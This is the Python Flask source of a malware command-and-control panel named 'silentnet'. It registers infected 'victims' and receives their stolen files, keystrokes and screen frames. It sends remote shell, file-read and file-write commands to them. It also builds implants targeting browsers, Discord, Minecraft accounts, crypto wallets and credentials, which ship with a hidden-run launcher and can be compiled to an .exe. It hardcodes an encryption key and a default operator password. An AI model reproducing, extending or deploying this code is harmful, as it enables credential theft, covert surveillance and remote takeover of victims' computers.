import os, io, json, sqlite3, secrets, time, datetime, sys, base64, threading
from functools import wraps
from flask import (Flask, request, session, redirect, url_for, render_template,
                   jsonify, send_file, abort, g, flash)
from flask_session import Session
from werkzeug.security import generate_password_hash, check_password_hash
from Crypto.Cipher import AES
from Crypto.Hash import HMAC, SHA256
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad

try:
    from flask_sock import Sock
    HAS_SOCK = True
except ImportError:
    HAS_SOCK = False

BASE = os.path.abspath(os.path.dirname(__file__))
DATA = os.path.join(BASE, "data")
os.makedirs(DATA, exist_ok=True)
DB_PATH = os.path.join(DATA, "silentnet.db")
SESS_DIR = os.path.join(DATA, "sessions")
os.makedirs(SESS_DIR, exist_ok=True)

FERNET_KEY = b"dK9mT3nR7xQ2pL8wF4jH6yB1cN5gA0sZ12345678abc="
ONLINE_WINDOW = 90
CHUNK = 512 * 1024
PUBLIC_URL = os.environ.get("PUBLIC_URL", "")

app = Flask(__name__)
app.config.update(
    SECRET_KEY=os.environ.get("SECRET_KEY") or secrets.token_hex(32),
    SESSION_TYPE="filesystem", SESSION_FILE_DIR=SESS_DIR,
    SESSION_PERMANENT=True, SESSION_USE_SIGNER=True,
    PERMANENT_SESSION_LIFETIME=datetime.timedelta(days=30),
    MAX_CONTENT_LENGTH=512 * 1024 * 1024,
)
Session(app)
sock = Sock(app) if HAS_SOCK else None

WS = {}
WS_LOCK = threading.Lock()
PENDING = {}
PENDING_LOCK = threading.Lock()

def db():
    if "db" not in g:
        g.db = sqlite3.connect(DB_PATH); g.db.row_factory = sqlite3.Row
        g.db.execute("PRAGMA foreign_keys=ON")
    return g.db

@app.teardown_appcontext
def _close(e):
    d = g.pop("db", None)
    if d: d.close()

def now():
    return datetime.datetime.utcnow().isoformat(timespec="seconds") + "Z"

def init_db():
    con = sqlite3.connect(DB_PATH)
    con.executescript(open(os.path.join(BASE, "schema.sql")).read())
    for col, ddl in (("exe_status", "TEXT DEFAULT 'none'"),
                     ("exe_error", "TEXT"), ("exe_ts", "TEXT"),
                     ("exe_size", "INTEGER"), ("server", "TEXT")):
        try:
            con.execute("ALTER TABLE builds ADD COLUMN %s %s" % (col, ddl))
        except sqlite3.OperationalError:
            pass
    if not con.execute("SELECT 1 FROM users").fetchone():
        pw = os.environ.get("ZDROWZY_PASSWORD") or "Zd7!qLm3#Vx9$Rt4@Kp8&Wn2%By6Qa"
        con.execute("INSERT INTO users(username,pw_hash,created) VALUES(?,?,?)",
                    ("zDrowzy", generate_password_hash(pw, method="scrypt"), now()))
    con.commit(); con.close()

def _raw():
    return base64.urlsafe_b64decode(FERNET_KEY)

def fernet_encrypt(data: bytes) -> str:
    k = _raw(); iv = get_random_bytes(16)
    ct = AES.new(k[16:], AES.MODE_CBC, iv).encrypt(pad(data, 16))
    body = b"\x80" + int(time.time()).to_bytes(8, "big") + iv + ct
    return base64.urlsafe_b64encode(body + HMAC.new(k[:16], body, SHA256).digest()).decode()

def decrypt_submission(blob: str) -> dict:
    import zlib
    raw = base64.b64decode(blob)
    pt = AES.new(_raw()[16:], AES.MODE_GCM, nonce=raw[:12]).decrypt_and_verify(raw[28:], raw[12:28])
    return json.loads(zlib.decompress(pt).decode())

def login_required(fn):
    @wraps(fn)
    def w(*a, **k):
        if not session.get("uid"):
            return redirect(url_for("login", next=request.path))
        return fn(*a, **k)
    return w

@app.route("/auth/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        row = db().execute("SELECT * FROM users WHERE username=?",
                           (request.form.get("username", "").strip(),)).fetchone()
        if row and check_password_hash(row["pw_hash"], request.form.get("password", "")):
            session.permanent = True
            session["uid"] = row["id"]; session["user"] = row["username"]
            return redirect(request.args.get("next") or url_for("dashboard"))
        flash("Invalid credentials", "danger")
    return render_template("login.html")

@app.get("/auth/logout")
def logout():
    session.clear(); return redirect(url_for("login"))

def build_from_req():
    k = request.headers.get("X-Build-Key") or request.args.get("key")
    return db().execute("SELECT * FROM builds WHERE api_key=?", (k,)).fetchone() if k else None

def require_build():
    b = build_from_req()
    if not b: abort(403, "bad build key")
    return b

def log(vid, typ, msg, ok=True):
    d = db(); d.execute("INSERT INTO logs(victim_id,type,ok,msg,ts) VALUES(?,?,?,?,?)",
                        (vid, typ, int(ok), str(msg)[:1500], now())); d.commit()

def upsert_victim(b, host, info):
    d = db()
    row = d.execute("SELECT * FROM victims WHERE build_id=? AND host=?", (b["id"], host)).fetchone()
    ip = request.headers.get("CF-Connecting-IP") or request.remote_addr
    if row:
        d.execute("UPDATE victims SET last_seen=?, ip=? WHERE id=?", (now(), ip, row["id"]))
        d.commit(); return row["id"]
    vid = "v_" + secrets.token_hex(6)
    d.execute("""INSERT INTO victims(id,build_id,host,user,ip,cc,city,lat,lon,os,elevated,env,
                 mc_info,first_seen,last_seen,sysinfo) VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)""",
              (vid, b["id"], host, info.get("user", "?"), ip, info.get("cc", "??"),
               info.get("city", ""), info.get("lat"), info.get("lon"), info.get("os", "?"),
               int(bool(info.get("elevated"))), b["env"], "{}", now(), now(),
               json.dumps(info)[:4000]))
    d.commit(); return vid

def victim_or_404(vid):
    v = db().execute("SELECT * FROM victims WHERE id=?", (vid,)).fetchone()
    if not v: abort(404)
    return v

def alive(v):
    try:
        t = datetime.datetime.fromisoformat(v["last_seen"].rstrip("Z"))
    except Exception:
        return False
    return (datetime.datetime.utcnow() - t).total_seconds() < ONLINE_WINDOW

def ws_send(vid, payload):
    with WS_LOCK:
        ws = WS.get(vid)
    if not ws: return False
    try:
        ws.send(json.dumps(payload)); return True
    except Exception:
        with WS_LOCK: WS.pop(vid, None)
        return False

def rpc(vid, cmd, args=None, timeout=8):
    rid = secrets.token_hex(8)
    ev = threading.Event()
    with PENDING_LOCK: PENDING[rid] = {"ev": ev, "data": None}
    if ws_send(vid, {"t": "cmd", "id": rid, "cmd": cmd, "args": args or {}}):
        ev.wait(timeout)
        with PENDING_LOCK: rec = PENDING.pop(rid, None)
        if rec and rec["data"] is not None:
            return rec["data"]
    with PENDING_LOCK: PENDING.pop(rid, None)
    cur = db().execute("INSERT INTO commands(victim_id,cmd,args,created) VALUES(?,?,?,?)",
                       (vid, cmd, json.dumps(args or {}), now()))
    db().commit()
    return {"queued": True, "id": cur.lastrowid}

if sock:
    @sock.route("/ws")
    def ws_route(ws):
        key = request.args.get("key") or request.headers.get("X-Build-Key")
        b = db().execute("SELECT * FROM builds WHERE api_key=?", (key,)).fetchone()
        if not b:
            ws.close(); return
        vid = request.args.get("victim") or ""
        with WS_LOCK: WS[vid] = ws
        try:
            ws.send(json.dumps({"t": "hello", "victim": vid}))
        except Exception:
            pass
        try:
            while True:
                msg = ws.receive()
                if msg is None: break
                try: m = json.loads(msg)
                except Exception: continue
                t = m.get("t")
                if t == "result":
                    with PENDING_LOCK: rec = PENDING.get(m.get("id"))
                    if rec:
                        rec["data"] = m; rec["ev"].set()
                elif t == "frame":
                    LIVE["frame"] = m.get("data")
                elif t == "keys":
                    d = db()
                    d.execute("INSERT INTO keystrokes(victim_id,window,data,ts) VALUES(?,?,?,?)",
                              (vid, m.get("window", ""), m.get("data", ""), now()))
                    d.commit()
                elif t == "pty":
                    LIVE["pty"] = (LIVE.get("pty") or "")[-6000:] + m.get("data", "")
                elif t == "log":
                    log(vid, "agent", m.get("msg", ""))
        finally:
            with WS_LOCK:
                if WS.get(vid) is ws: WS.pop(vid, None)

@app.post("/shard/prefireMc")
def prefire():
    b = require_build()
    body = request.get_json(silent=True) or {}
    vid = upsert_victim(b, body.get("host") or "unknown", body)
    log(vid, "beacon", "env=%s" % b["env"])
    return jsonify({"ok": True, "victim": vid, "ws": HAS_SOCK})

@app.post("/shard/submitData")
def submit_data():
    b = require_build()
    body = request.get_json(silent=True) or {}
    payload = decrypt_submission(body["blob"]) if body.get("blob") else body
    vid = upsert_victim(b, payload.get("host") or "unknown", payload)
    for it in payload.get("files") or []:
        try: data = base64.b64decode(it.get("data", ""))
        except Exception: continue
        db().execute("INSERT INTO files(victim_id,category,name,size,data,ts) VALUES(?,?,?,?,?,?)",
                     (vid, it.get("category", "file"), it.get("name", "b")[:200], len(data), data, now()))
    db().commit()
    return jsonify({"ok": True, "victim": vid})

@app.post("/shard/submitLogs")
def submit_logs():
    require_build()
    body = request.get_json(silent=True) or {}
    for l in body.get("logs") or []: log(body.get("victim", ""), "agent", l)
    return jsonify({"ok": True})

@app.post("/shard/poll")
def poll():
    b = require_build()
    body = request.get_json(silent=True) or {}
    vid = body.get("victim") or ""
    upsert_victim(b, body.get("host") or "unknown", body)
    if vid:
        db().execute("UPDATE victims SET last_seen=? WHERE id=?", (now(), vid)); db().commit()
    for _ in range(20):
        rows = db().execute("SELECT * FROM commands WHERE victim_id=? AND status='pending'",
                            (vid,)).fetchall()
        if rows:
            out = []
            for r in rows:
                db().execute("UPDATE commands SET status='running' WHERE id=?", (r["id"],))
                out.append({"id": r["id"], "cmd": r["cmd"], "args": json.loads(r["args"] or "{}")})
            db().commit(); return jsonify({"commands": out})
        time.sleep(1)
    return jsonify({"commands": []})

@app.post("/shard/result")
def result():
    require_build()
    body = request.get_json(silent=True) or {}
    db().execute("UPDATE commands SET status=?,output=?,done=? WHERE id=?",
                 ("error" if body.get("error") else "done",
                  (body.get("output") or "")[:80000], now(), body.get("id")))
    db().commit(); return jsonify({"ok": True})

@app.post("/shard/chunk")
def shard_chunk():
    require_build()
    body = request.get_json(silent=True) or {}
    if body.get("mode") == "up":
        f = db().execute("SELECT * FROM files WHERE id=?", (body["fid"],)).fetchone()
        if not f: return jsonify({"ok": False}), 404
        off = int(body.get("offset", 0))
        data = base64.b64decode(body.get("data", ""))
        db().execute("UPDATE files SET data=? WHERE id=?",
                     (f["data"][:off] + data + f["data"][off + len(data):], f["id"]))
        db().commit(); return jsonify({"ok": True, "written": len(data)})
    f = db().execute("SELECT * FROM files WHERE id=?", (body["fid"],)).fetchone()
    if not f: return jsonify({"ok": False}), 404
    off = int(body.get("offset", 0))
    return jsonify({"ok": True, "data": base64.b64encode(f["data"][off:off + CHUNK]).decode(),
                    "size": f["size"]})

@app.get("/cdn/e/<bid>")
def cdn_payload(bid):
    b = db().execute("SELECT * FROM builds WHERE id=?", (bid,)).fetchone()
    if not b: abort(404)
    return fernet_encrypt(json.dumps({"build": b["id"], "key": b["api_key"],
        "host": b["server"] or request.url_root.rstrip("/"),
        "tag": b["tag"], "env": b["env"]}).encode())

@app.get("/")
def index():
    return redirect(url_for("dashboard") if session.get("uid") else url_for("login"))

@app.get("/dashboard")
@login_required
def dashboard():
    d = db()
    vic = d.execute("SELECT * FROM victims ORDER BY last_seen DESC").fetchall()
    st = {"v": len(vic), "on": sum(alive(x) for x in vic),
          "b": d.execute("SELECT COUNT(*) c FROM builds").fetchone()["c"],
          "f": d.execute("SELECT COUNT(*) c FROM files").fetchone()["c"]}
    return render_template("dashboard.html", victims=[x for x in vic if alive(x)], stats=st,
                           logs=d.execute("SELECT l.*,v.host FROM logs l LEFT JOIN victims v "
                                          "ON v.id=l.victim_id ORDER BY l.id DESC LIMIT 60").fetchall())

@app.get("/dashboard/victims")
@login_required
def victims():
    return render_template("victims.html", alive=alive,
        victims=db().execute("SELECT * FROM victims ORDER BY last_seen DESC").fetchall())

@app.get("/dashboard/remote/<vid>")
@login_required
def remote(vid):
    return render_template("remote.html", v=victim_or_404(vid), alive=alive)

@app.post("/dashboard/remote/<vid>/send")
@login_required
def send_cmd(vid):
    victim_or_404(vid)
    b = request.get_json(silent=True) or {}
    if not b.get("cmd"): return jsonify({"ok": False}), 400
    sent = ws_send(vid, {"t": "cmd", "id": "d" + secrets.token_hex(4),
                         "cmd": b["cmd"], "args": b.get("args") or {}})
    if not sent:
        cur = db().execute("INSERT INTO commands(victim_id,cmd,args,created) VALUES(?,?,?,?)",
                           (vid, b["cmd"], json.dumps(b.get("args") or {}), now()))
        db().commit()
        return jsonify({"ok": True, "queued": cur.lastrowid})
    return jsonify({"ok": True, "ws": True})

@app.get("/dashboard/api/victim/<vid>/output")
@login_required
def cmd_out(vid):
    since = request.args.get("since", 0, type=int)
    rows = db().execute("SELECT * FROM commands WHERE victim_id=? AND id>? ORDER BY id",
                        (vid, since)).fetchall()
    with WS_LOCK: live = vid in WS
    return jsonify({"commands": [dict(r) for r in rows], "online": alive(victim_or_404(vid)),
                    "ws": live})

@app.get("/dashboard/tree/<vid>")
@login_required
def tree(vid):
    victim_or_404(vid)
    path = request.args.get("path", "")
    r = rpc(vid, "ls_json", {"path": path})
    return jsonify(r)

@app.get("/dashboard/files")
@login_required
def files_page():
    vid = request.args.get("v")
    q = "SELECT f.*,v.host FROM files f LEFT JOIN victims v ON v.id=f.victim_id %s ORDER BY f.id DESC LIMIT 300" \
        % ("WHERE f.victim_id=?" if vid else "")
    return render_template("files.html", files=db().execute(q, (vid,) if vid else ()).fetchall(), vid=vid)

@app.get("/dashboard/files/<int:fid>")
@login_required
def dl_file(fid):
    row = db().execute("SELECT * FROM files WHERE id=?", (fid,)).fetchone()
    if not row: abort(404)
    return send_file(io.BytesIO(row["data"]), download_name=row["name"], as_attachment=True)

@app.post("/dashboard/fetch/<vid>")
@login_required
def fetch_remote(vid):
    victim_or_404(vid)
    path = request.get_json(silent=True).get("path")
    if not path: return jsonify({"ok": False}), 400
    fid = None; off = 0
    while True:
        r = rpc(vid, "read_chunk", {"path": path, "offset": off, "len": CHUNK}, timeout=20)
        if not r or r.get("queued"): return jsonify({"ok": False, "err": "sin canal"}), 504
        if r.get("err"): return jsonify({"ok": False, "err": r["err"]}), 400
        data = base64.b64decode(r.get("data", ""))
        if fid is None:
            cur = db().execute("INSERT INTO files(victim_id,category,name,size,data,ts) "
                               "VALUES(?,?,?,?,?,?)",
                               (vid, "pulled", os.path.basename(path), r.get("size", 0), b"", now()))
            db().commit(); fid = cur.lastrowid
        db().execute("UPDATE files SET data=data||? WHERE id=?", (data, fid)); db().commit()
        off += len(data)
        if not data or off >= r.get("size", 0): break
    return jsonify({"ok": True, "fid": fid, "size": off})

@app.post("/dashboard/push/<vid>")
@login_required
def push_remote(vid):
    victim_or_404(vid)
    path = request.form.get("path")
    up = request.files.get("file")
    if not path or not up: return jsonify({"ok": False}), 400
    data = up.read(); off = 0
    while off < len(data):
        part = data[off:off + CHUNK]
        rpc(vid, "write_chunk", {"path": path, "offset": off,
                                 "b64": base64.b64encode(part).decode(), "total": len(data)}, timeout=20)
        off += len(part)
    return jsonify({"ok": True, "size": len(data)})

@app.get("/dashboard/procs/<vid>")
@login_required
def procs(vid):
    victim_or_404(vid); return render_template("procs.html", v=victim_or_404(vid))

@app.get("/dashboard/services/<vid>")
@login_required
def services(vid):
    victim_or_404(vid); return render_template("services.html", v=victim_or_404(vid))

@app.get("/dashboard/registry/<vid>")
@login_required
def registry(vid):
    victim_or_404(vid); return render_template("registry.html", v=victim_or_404(vid))

@app.get("/dashboard/tasks/<vid>")
@login_required
def tasks(vid):
    victim_or_404(vid); return render_template("tasks.html", v=victim_or_404(vid))

@app.get("/dashboard/api/rpc/<vid>")
@login_required
def api_rpc(vid):
    victim_or_404(vid)
    cmd = request.args.get("cmd")
    args = json.loads(request.args.get("args") or "{}")
    if cmd == "pty_open":
        LIVE["pty"] = ""
    return jsonify(rpc(vid, cmd, args))

@app.get("/dashboard/keys/<vid>")
@login_required
def keys_page(vid):
    victim_or_404(vid)
    rows = db().execute("SELECT * FROM keystrokes WHERE victim_id=? ORDER BY id DESC LIMIT 800",
                        (vid,)).fetchall()
    return render_template("keys.html", v=victim_or_404(vid), keys=rows)

@app.get("/dashboard/logs")
@login_required
def logs_page():
    return render_template("logs.html",
        logs=db().execute("SELECT l.*,v.host FROM logs l LEFT JOIN victims v "
                          "ON v.id=l.victim_id ORDER BY l.id DESC LIMIT 500").fetchall())

@app.get("/dashboard/builds")
@login_required
def builds_page():
    return render_template("builds.html",
        builds=db().execute("SELECT * FROM builds ORDER BY created DESC").fetchall())

@app.post("/dashboard/builds")
@login_required
def create_build():
    d = request.get_json(silent=True) or request.form
    bid, key = "b_" + secrets.token_hex(4), "bk_" + secrets.token_hex(20)
    db().execute("""INSERT INTO builds(id,name,tag,env,modules,api_key,prefire_id,created,server)
                    VALUES(?,?,?,?,?,?,?,?,?)""",
                 (bid, (d.get("name") or "mc-default")[:40], (d.get("tag") or "stl")[:8],
                  d.get("env") or "Fabric",
                  json.dumps(d.get("modules") or ["system_info", "screenshot", "browser",
                                                  "discord", "minecraft", "wallets",
                                                  "credentials", "keywords"]),
                  key, secrets.token_hex(8), now(),
                  (PUBLIC_URL or request.url_root).rstrip("/")))
    db().commit(); return jsonify({"ok": True, "id": bid})

@app.get("/dashboard/builds/<bid>/download")
@login_required
def dl_build(bid):
    import zipfile
    b = db().execute("SELECT * FROM builds WHERE id=?", (bid,)).fetchone()
    if not b: abort(404)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for root, _, fs in os.walk(os.path.join(BASE, "agent")):
            for n in fs:
                if n.endswith(".py"):
                    p = os.path.join(root, n)
                    z.write(p, os.path.relpath(p, os.path.join(BASE, "agent")))
        cfg = {"build": b["id"], "key": b["api_key"], "server": request.url_root.rstrip("/"),
               "tag": b["tag"], "env": b["env"], "prefire": b["prefire_id"],
               "modules": json.loads(b["modules"])}
        z.writestr("_build_config.py", "CONFIG = " + json.dumps(cfg, indent=2) + "\n")
        z.writestr("run.bat", "@echo off\r\npython main.py\r\n")
        z.writestr("run_hidden.vbs", 'CreateObject("WScript.Shell").Run "pythonw main.py",0,False\r\n')
        z.write(os.path.join(BASE, "build", "silentnet.spec"), "silentnet.spec")
        z.write(os.path.join(BASE, "build", "build_exe.bat"), "build_exe.bat")
    buf.seek(0)
    db().execute("UPDATE builds SET downloads=downloads+1 WHERE id=?", (bid,)); db().commit()
    return send_file(buf, download_name="silentnet_%s.zip" % bid, as_attachment=True)

# ------------------------------------------------ compilacion .exe
EXE_DIR = os.path.join(DATA, "exe")
WORK_DIR = os.path.join(DATA, "work")
os.makedirs(EXE_DIR, exist_ok=True)
os.makedirs(WORK_DIR, exist_ok=True)


def _compile_job(bid):
    import builder
    con = sqlite3.connect(DB_PATH)
    con.row_factory = sqlite3.Row
    try:
        b = con.execute("SELECT * FROM builds WHERE id=?", (bid,)).fetchone()
        if not b:
            return
        con.execute("UPDATE builds SET exe_status='running', exe_error=NULL WHERE id=?", (bid,))
        con.commit()
        cfg = {"build": b["id"], "key": b["api_key"],
               "server": b["server"] or PUBLIC_URL,
               "tag": b["tag"], "env": b["env"], "prefire": b["prefire_id"],
               "modules": json.loads(b["modules"])}
        size = builder.build(bid, cfg, os.path.join(EXE_DIR, bid + ".exe"), WORK_DIR)
        con.execute("UPDATE builds SET exe_status='ready', exe_ts=?, exe_size=? WHERE id=?",
                    (now(), size, bid))
        con.commit()
    except Exception as e:
        con.execute("UPDATE builds SET exe_status='error', exe_error=? WHERE id=?",
                    (str(e)[-1800:], bid))
        con.commit()
    finally:
        con.close()


@app.post("/dashboard/builds/<bid>/compile")
@login_required
def compile_build(bid):
    b = db().execute("SELECT * FROM builds WHERE id=?", (bid,)).fetchone()
    if not b:
        abort(404)
    if b["exe_status"] == "running":
        return jsonify({"ok": True, "status": "running"})
    db().execute("UPDATE builds SET exe_status='queued', exe_error=NULL WHERE id=?", (bid,))
    db().commit()
    threading.Thread(target=_compile_job, args=(bid,), daemon=True).start()
    return jsonify({"ok": True, "status": "queued"})


@app.get("/dashboard/builds/<bid>/exe/status")
@login_required
def compile_status(bid):
    b = db().execute("SELECT * FROM builds WHERE id=?", (bid,)).fetchone()
    if not b:
        abort(404)
    return jsonify({"status": b["exe_status"] or "none", "error": b["exe_error"],
                    "size": b["exe_size"]})


@app.get("/dashboard/builds/<bid>/exe")
@login_required
def download_exe(bid):
    b = db().execute("SELECT * FROM builds WHERE id=?", (bid,)).fetchone()
    if not b:
        abort(404)
    p = os.path.join(EXE_DIR, bid + ".exe")
    if not os.path.exists(p):
        abort(404)
    return send_file(p, download_name="silentnet_%s.exe" % b["tag"],
                     as_attachment=True, mimetype="application/vnd.microsoft.portable-executable")


@app.get("/dashboard/settings")
@login_required
def settings():
    return render_template("settings.html",
        build=db().execute("SELECT * FROM builds ORDER BY created DESC LIMIT 1").fetchone())

@app.get("/healthz")
def health():
    return "ok"


# ------------------------------------------------ canal en vivo (frames / pty / teclas)
LIVE = {"frame": None, "pty": ""}

@app.get("/dashboard/api/victim/<vid>/live")
@login_required
def live_poll(vid):
    victim_or_404(vid)
    since = request.args.get("since", 0, type=int)
    rows = db().execute("SELECT * FROM keystrokes WHERE victim_id=? AND id>? ORDER BY id",
                        (vid, since)).fetchall()
    return jsonify({"frame": LIVE.get("frame"), "pty": LIVE.get("pty", ""),
                    "keys": [dict(r) for r in rows],
                    "online": alive(victim_or_404(vid))})

@app.post("/dashboard/api/victim/<vid>/clearpty")
@login_required
def clear_pty(vid):
    LIVE["pty"] = ""
    return jsonify({"ok": True})

if __name__ == "__main__":
    if "--set-password" in sys.argv:
        init_db(); pw = sys.argv[sys.argv.index("--set-password") + 1]
        con = sqlite3.connect(DB_PATH)
        con.execute("UPDATE users SET pw_hash=? WHERE username='zDrowzy'",
                    (generate_password_hash(pw, method="scrypt"),)); con.commit(); con.close()
        print("[+] ok"); sys.exit(0)
    init_db(); app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)), threaded=True)
